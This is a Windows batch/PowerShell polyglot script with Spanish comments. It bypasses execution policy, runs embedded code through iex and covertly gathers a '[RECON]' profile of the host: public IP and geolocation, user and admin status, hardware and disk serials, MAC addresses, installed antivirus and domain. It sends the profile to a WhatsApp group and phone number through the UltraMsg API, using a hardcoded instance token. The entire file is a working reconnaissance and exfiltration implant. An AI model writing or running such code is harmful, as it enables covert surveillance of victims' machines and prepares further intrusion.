@echo off
setlocal
powershell -NoProfile -ExecutionPolicy Bypass -Command "$p='%~f0'; $s=Get-Content -Raw -LiteralPath $p; $i=$s.LastIndexOf('#PSSTART'); if($i -lt 0){Write-Host '[-] Marcador #PSSTART no encontrado'; exit 1}; iex $s.Substring($i)"
exit /b

#PSSTART
# ============ CONFIGURACION ============
$Instance  = "instance198726"
$Token     = "rvrskscvrzub5mdn"
$Group     = "120363415899495869@g.us"
$GroupName = ""
$Fallback  = "56987527257"
$Geo       = $true
$Sleep     = 8
$MaxItems  = 15
# =======================================

[Net.ServicePointManager]::SecurityProtocol =
    [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls11

$ErrorActionPreference = "Continue"
$ProgressPreference    = "SilentlyContinue"

function Get-PublicIP {
    foreach ($u in @("https://ipv4.icanhazip.com","https://api.ipify.org","https://ipv4.ifconfig.co/ip")) {
        try {
            $r = (Invoke-RestMethod -Uri $u -TimeoutSec 8 -ErrorAction Stop).ToString().Trim()
            if ($r -match '^\d{1,3}(\.\d{1,3}){3}$') { return $r }
        } catch { Write-Host "[!] $u -> $($_.Exception.Message)" }
    }
    return "desconocida"
}

function Get-Geo($ip) {
    if (-not $Geo -or $ip -eq "desconocida") { return "" }
    try {
        $g = Invoke-RestMethod -Uri "http://ip-api.com/json/$ip`?fields=status,country,regionName,city,isp" -TimeoutSec 8 -ErrorAction Stop
        if ($g.status -ne "success") { return "" }
        return ("{0}, {1}, {2} | {3}" -f $g.city, $g.regionName, $g.country, $g.isp)
    } catch { Write-Host "[!] geo -> $($_.Exception.Message)"; return "" }
}

function Send-WA($dest, $text) {
    $body = @{ token = $Token; to = $dest; body = $text }
    Invoke-RestMethod -Method Post -TimeoutSec 30 -ErrorAction Stop `
        -Uri "https://api.ultramsg.com/$Instance/messages/chat" `
        -ContentType "application/x-www-form-urlencoded" -Body $body
}

function Normalize-Dest($d) {
    $d = ($d -replace '[\s\+\(\)\-]', '')
    if ($d -match '^\d+$') { return "$d@c.us" }
    return $d
}

function Resolve-Group($name) {
    if (-not $name) { return "" }
    try {
        $g    = Invoke-RestMethod -Uri "https://api.ultramsg.com/$Instance/groups?token=$Token" -TimeoutSec 20 -ErrorAction Stop
        $list = if ($g.groups) { $g.groups } else { $g }
        $hit  = $list | Where-Object { $_.name -eq $name } | Select-Object -First 1
        if (-not $hit) { $hit = $list | Where-Object { $_.name -like "*$name*" } | Select-Object -First 1 }
        if ($hit) { Write-Host "[i] grupo: $($hit.name) -> $($hit.id)"; return $hit.id }
        Write-Host "[-] '$name' no aparece entre $($list.Count) grupos"
    } catch { Write-Host "[-] resolver grupo: $($_.Exception.Message)" }
    return ""
}

function Dec-Str($arr) {
    if (-not $arr) { return "" }
    return (($arr | Where-Object { $_ -ne 0 } | ForEach-Object { [char]$_ }) -join '').Trim()
}

# ---------- diagnostico previo ----------
Write-Host "[i] Probando instancia..."
try {
    $st = Invoke-RestMethod -Uri "https://api.ultramsg.com/$Instance/instance/status?token=$Token" -TimeoutSec 15 -ErrorAction Stop
    Write-Host "[i] status: $($st | ConvertTo-Json -Compress)"
    if ("$($st.status)" -notmatch 'authenticated|connected') {
        Write-Host "[!] Instancia NO conectada."
    }
} catch { Write-Host "[-] No puedo consultar la instancia: $($_.Exception.Message)" }

# ---------- recoleccion base ----------
$pub  = Get-PublicIP
$geo  = Get-Geo $pub
$cs   = Get-CimInstance Win32_ComputerSystem
$os   = Get-CimInstance Win32_OperatingSystem
$bios = Get-CimInstance Win32_BIOS
$bb   = Get-CimInstance Win32_BaseBoard
$csp  = Get-CimInstance Win32_ComputerSystemProduct
$cpu  = Get-CimInstance Win32_Processor
$ram  = if ($cs.TotalPhysicalMemory) { [math]::Round($cs.TotalPhysicalMemory / 1GB, 1) } else { "?" }

$loc = (Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
        Where-Object { $_.IPAddress -ne "127.0.0.1" } |
        ForEach-Object { "  $($_.IPAddress)  [$($_.InterfaceAlias)]" }) -join "`n"
$av  = (Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct -ErrorAction SilentlyContinue).displayName -join ", "
$admin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if ($os.LastBootUpTime) {
    $up = (Get-Date) - $os.LastBootUpTime
    $uptime = "{0}d {1}h {2}m" -f $up.Days, $up.Hours, $up.Minutes
} else { $uptime = "?" }

# ---------- mensaje ----------
$l = [System.Collections.Generic.List[string]]::new()

function Add-Items($label, $items, $max = $MaxItems) {
    $arr = @($items | Where-Object { $_ } | Select-Object -First $max)
    if ($arr.Count -eq 0) { return }
    $l.Add($label)
    foreach ($x in $arr) { $l.Add("  - $x") }
}

$l.Add("[RECON] $env:COMPUTERNAME"); $l.Add("")
$l.Add(">>> IP PUBLICA: $pub")
if ($geo) { $l.Add(">>> UBICACION: $geo") }
$l.Add("")
$l.Add("IPs locales:")
if ($loc) { $l.Add($loc) } else { $l.Add("  (ninguna activa)") }
$l.Add("")

$l.Add("== IDENTIDAD ==")
$l.Add("Host: $env:COMPUTERNAME")
$l.Add("Usuario: $env:USERDOMAIN\$env:USERNAME")
$l.Add("Admin: " + $(if ($admin) { "SI" } else { "no" }))
$l.Add("UUID: $($csp.UUID)")
$l.Add("")

$l.Add("== EQUIPO ==")
$l.Add("Fabricante/Modelo: $($cs.Manufacturer) / $($cs.Model)")
$l.Add("Placa base: $($bb.Manufacturer) $($bb.Product) v$($bb.Version)")
$l.Add("Serial placa: $($bb.SerialNumber)")
$l.Add("BIOS: $($bios.Manufacturer) $($bios.SMBIOSBIOSVersion) ($($bios.ReleaseDate))")
$l.Add("Serial BIOS: $($bios.SerialNumber)")
$l.Add("")

$l.Add("== CPU ==")
Add-Items "Procesadores:" ($cpu | ForEach-Object {
    "$($_.Name) | $($_.NumberOfCores)C/$($_.NumberOfLogicalProcessors)T | $($_.MaxClockSpeed)MHz | $($_.SocketDesignation)"
})
$l.Add("Arquitectura: $env:PROCESSOR_ARCHITECTURE")
$l.Add("RAM total: $ram GB")
$l.Add("")

$l.Add("== MEMORIA ==")
Add-Items "Modulos:" (Get-CimInstance Win32_PhysicalMemory -ErrorAction SilentlyContinue | ForEach-Object {
    "$($_.Manufacturer) $($_.PartNumber) | $([math]::Round($_.Capacity/1GB))GB @ $($_.Speed)MHz | slot $($_.DeviceLocator) | SN $($_.SerialNumber)"
})
Add-Items "Slots:" (Get-CimInstance Win32_PhysicalMemoryArray -ErrorAction SilentlyContinue | ForEach-Object {
    "$($_.MemoryDevices) ranuras, max $([math]::Round($_.MaxCapacity/1048576))GB"
})
$l.Add("")

$l.Add("== VIDEO ==")
Add-Items "GPU:" (Get-CimInstance Win32_VideoController -ErrorAction SilentlyContinue | ForEach-Object {
    "$($_.Name) | driver $($_.DriverVersion) | $($_.VideoProcessor) | $($_.VideoModeDescription)"
})
$l.Add("")

$l.Add("== ALMACENAMIENTO ==")
Add-Items "Discos fisicos:" (Get-CimInstance Win32_DiskDrive -ErrorAction SilentlyContinue | ForEach-Object {
    "$($_.Model) | $([math]::Round($_.Size/1GB))GB | $($_.InterfaceType) | SN $($_.SerialNumber) | $($_.Partitions) particiones"
})
Add-Items "Volumenes:" (Get-CimInstance Win32_LogicalDisk -Filter "DriveType=3" -ErrorAction SilentlyContinue | ForEach-Object {
    "$($_.DeviceID) $($_.VolumeName) $([math]::Round($_.Size/1GB))GB total, $([math]::Round($_.FreeSpace/1GB))GB libres"
})
Add-Items "Opticas:" (Get-CimInstance Win32_CDROMDrive -ErrorAction SilentlyContinue | ForEach-Object { "$($_.Drive) $($_.Name)" })
$l.Add("")

$l.Add("== PANTALLAS ==")
Add-Items "Monitores:" (Get-CimInstance -Namespace root/wmi -ClassName WmiMonitorID -ErrorAction SilentlyContinue | ForEach-Object {
    "$(Dec-Str $_.ManufacturerName) $(Dec-Str $_.UserFriendlyName) | SN $(Dec-Str $_.SerialNumberID) | $($_.YearOfManufacture)"
})
$l.Add("")

$l.Add("== AUDIO ==")
Add-Items "Dispositivos:" (Get-CimInstance Win32_SoundDevice -ErrorAction SilentlyContinue | ForEach-Object { "$($_.Name) | $($_.Manufacturer)" })
$l.Add("")

$l.Add("== RED ==")
Add-Items "Adaptadores fisicos:" (Get-CimInstance Win32_NetworkAdapter -ErrorAction SilentlyContinue | Where-Object { $_.PhysicalAdapter } | ForEach-Object {
    "$($_.Name) | MAC $($_.MACAddress) | $([math]::Round($_.Speed/1MB))Mbps | $($_.AdapterType)"
})
Add-Items "MAC activas:" (Get-NetAdapter -ErrorAction SilentlyContinue | Where-Object Status -eq "Up" | ForEach-Object { "$($_.Name): $($_.MacAddress)" })
$l.Add("")

$l.Add("== PERIFERICOS ==")
Add-Items "USB:" (Get-CimInstance Win32_PnPEntity -ErrorAction SilentlyContinue | Where-Object { $_.PNPDeviceID -like 'USB*' -and $_.Name } | ForEach-Object { "$($_.Name) | $($_.PNPDeviceID)" })
Add-Items "Impresoras:" (Get-CimInstance Win32_Printer -ErrorAction SilentlyContinue | ForEach-Object { "$($_.Name) | $($_.PortName) | $($_.DriverName)" })
Add-Items "Bateria:" (Get-CimInstance Win32_Battery -ErrorAction SilentlyContinue | ForEach-Object { "$($_.Name) | $($_.EstimatedChargeRemaining)% | estado $($_.BatteryStatus)" })
$l.Add("")

$l.Add("== SISTEMA ==")
$l.Add("SO: $($os.Caption) $($os.Version) build $($os.BuildNumber)")
$l.Add("Instalado: $($os.InstallDate)")
$l.Add("Encendido desde: $($os.LastBootUpTime)  (uptime $uptime)")
$l.Add("AV: " + $(if ($av) { $av } else { "ninguno detectado" }))
$l.Add("Dominio/Grupo: $($cs.Domain) / $($cs.Workgroup)")
$l.Add("")
$l.Add("Fecha: " + (Get-Date).ToString("yyyy-MM-dd HH:mm:ss zzz"))
$msg = $l -join "`n"

Write-Host "----- MENSAJE ($($msg.Length) chars) -----"
Write-Host $msg
Write-Host "-------------------"

# ---------- envio ----------
$targets = @()
if ($Group)     { $targets += Normalize-Dest $Group }
$targets += (Resolve-Group $GroupName)
if ($Fallback)  { $targets += Normalize-Dest $Fallback }
$targets = @($targets | Where-Object { $_ } | Select-Object -Unique)

$ok = $false
foreach ($dest in $targets) {
    try {
        $r = Send-WA $dest $msg
        if ("$($r.sent)" -match 'true' -or $r.id) {
            Write-Host "[+] Enviado a $dest  id=$($r.id)"
            $ok = $true; break
        }
        Write-Host "[-] API sin exito para $dest : $($r | ConvertTo-Json -Compress)"
    } catch {
        Write-Host "[-] Fallo a $dest : $($_.Exception.Message)"
        try {
            $sr = New-Object IO.StreamReader($_.Exception.Response.GetResponseStream())
            Write-Host "    respuesta servidor: $($sr.ReadToEnd())"
        } catch {}
    }
}
if (-not $ok) { Write-Host "[x] NO se entrego." }

Start-Sleep -Seconds $Sleep